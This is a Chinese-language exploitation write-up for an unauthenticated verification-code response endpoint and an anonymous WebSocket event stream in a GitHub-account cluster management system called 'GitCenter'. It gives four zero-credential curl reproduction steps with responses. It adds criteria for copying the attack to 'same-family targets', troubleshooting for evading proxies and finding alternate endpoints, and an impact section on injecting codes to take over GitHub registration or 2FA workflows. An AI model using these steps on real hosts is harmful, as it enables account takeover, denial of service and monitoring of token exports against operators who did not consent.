# GitCenter /api/v1/ws/respond 未鉴权回执写通道（附匿名 WS 事件流取证）

## 0. 适用范围与前提
- 目标：GitCenter 系（FastAPI/uvicorn + Caddy 前置，产品自述 "GitHub 账户集群管理系统 · REST + WebSocket"，API v1.0.0）。
- 零账号 / 零 Cookie / 零 Authorization。
- 必须 `curl --noproxy '*'` 直连源站（走 mitm 代理会改写响应或 TLS 中断，得假阴性）。
- WebSocket 握手必须 `--http1.1`：HTTP/2 下同一 Upgrade 请求返回 404，极易误判「WS 关闭」。
- 契约可先自证：`GET /openapi.json` 匿名 200，其中 `Ws Respond` 描述为「Manual 收码等同步 request 的 HTTP 回执通道（前端也可走 WebSocket）」，schema `WsRespondRequest = {req_id: string(必填), response: object|null}`。

## 1. 业务语义（为什么这是个洞）
站点有完整 admin 鉴权：`GET /api/v1/auth/status` 匿名只回 `{"admin_enabled":true,"api_key_required":false,"authenticated":false,...}`。
但 `POST /api/v1/ws/respond` 是 workflow 的人工输入回执通道：当 GitHub 注册 / 改绑 / 2FA / PAT 导出流程需要人工收码时，后端通过 WebSocket `/api/v1/ws` 广播 `manual_code_needed`（含 `req_id`、`account_id`、`username`、`email`、`expected{from,subject,code_type}`），前端拿到后把用户填的验证码 POST 到 `ws/respond` 完成回执。
该端点未被纳入鉴权中间件 ⇒ 任何人可伪造回执，向等待中的 workflow 注入任意验证码或 `cancelled` 取消指令。

## 2. 复现（四步，全部零凭据）

### ① 对照组：证明中间件在工作
```bash
curl -sk --noproxy '*' -H 'Content-Type: application/json' -X POST \
  -d '{"search":"id=1"}' https://<HOST>/api/v1/accounts/ids-by-filter -w '\n[%{http_code}]\n'
```
```
HTTP/2 401
{"error":"unauthorized","message":"Admin login required; POST /api/v1/auth/login first","detail":null}
```
（同批同刻 21 条业务路径 + 随机不存在路径均为该 401/102B 形态。）

### ② 主判据：匿名写入回执
```bash
curl -sk --noproxy '*' -H 'Content-Type: application/json' -X POST \
  -d '{"req_id":"zz-no-such-req-9f3a","response":{"code":"123456"}}' \
  https://<HOST>/api/v1/ws/respond -w '\n[%{http_code} %{size_download}B]\n'
```
```
HTTP/2 200 / 35B
{"ok":true,"message":"responded"}
```
要点：`req_id` 不存在（`zz-no-such-req-9f3a`）也返回成功 ⇒ 端点不对 req_id 做存在性/绑定校验，写入无条件通过。

### ③ 排除「统一拦截层伪装的 200」
```bash
curl -sk --noproxy '*' -H 'Content-Type: application/json' -X POST -d '{}' \
  https://<HOST>/api/v1/ws/respond -w '\n[%{http_code}]\n'
```
```
HTTP/2 422
{"detail":[{"type":"missing","loc":["body","req_id"],"msg":"Field required"}]}
```
字段级 422 证明请求已穿过框架层进入业务参数校验；若为边缘/网关统一伪装，不会回 pydantic 风格 detail。

### ④ 匿名 WebSocket：req_id 的来源
```bash
curl -sk --noproxy '*' -m 10 --http1.1 -i -N \
  -H 'Connection: Upgrade' -H 'Upgrade: websocket' \
  -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' \
  https://<HOST>/api/v1/ws
```
```
HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=
```
无 Cookie 完成 wss 会话后，`{"type":"ping"}` → `{"type":"pong"}` 即证明会话可用。
前端契约（`/static/js/ws.js`、`dialog_manual_code.js`）显示事件分支：
- `manual_code_needed` → `openManualCodeModal(kw)`，kw 含 `req_id` / `account_id` / `username` / `email` / `expected`
- `batch_pat_export_ready` → `success_count` / `submitted_count` / `format`（批量 GitHub PAT 导出完成通知）
- `import_started` / `import_finished` → `task_id` / `stats` / CSV 文件名

## 3. 判据总结（同族目标照抄）
1) 同一时刻、同一批，其他 `/api/v1/*` 业务端点必须 401（证明中间件在位）；
2) `POST /api/v1/ws/respond` 匿名 200 且回 `responded`（证明该端点缺守卫）；
3) 空体 422 带 pydantic detail（证明 200 来自业务层，不是边缘层伪装）；
4) `GET /api/v1/ws` 匿名 101（证明 req_id 可被动获取，写通道有实际利用前置）。
四条齐 → 定性「未鉴权写通道」，severity high。

## 4. 影响与边界
- 影响：可对正在等待人工输入的 GitHub 注册/改绑/2FA workflow 投递任意验证码（完成绑定/接管流程）或 `cancelled`（拒绝服务式打断）；也可借 `batch_pat_export_ready` 事件被动掌握 PAT 批量导出节奏。
- 边界（实测范围）：本轮用**不存在的 req_id** 证明写入面无鉴权与无绑定校验；WS 只验证了匿名 101 与 ping/pong 会话，**未在真实 `manual_code_needed` 事件上完成端到端注入**，故「注入后 workflow 真的被改写」属语义推论，需在有活跃 workflow 时补验。
- 已知同类面：`/openapi.json` 匿名可读（另条已入库），可用于先读契约再打；`/api/v1/auth/status`、`/api/v1/health` 为设计上公开的良性端点。

## 5. 失败排查
- **401**：该实例已把本端点纳入中间件（或前置层拦截）→ 换其他回执类端点（前端 JS 里搜 `respond`、`reply`、`manual`）。
- **404/000 且只在 Upgrade 时出现**：用了 HTTP/2，改 `--http1.1`。
- **走代理后全部 401/超时**：`--noproxy '*'`，必要时 python `ProxyHandler({})`。
- **看到 422 就以为没洞**：422 只说明参数缺失，必须带齐 req_id 再判一次。
- **拿不到 manual_code_needed**：事件只在有活跃 workflow 时广播，先触发一个注册/改绑流程，再挂 WS 监听。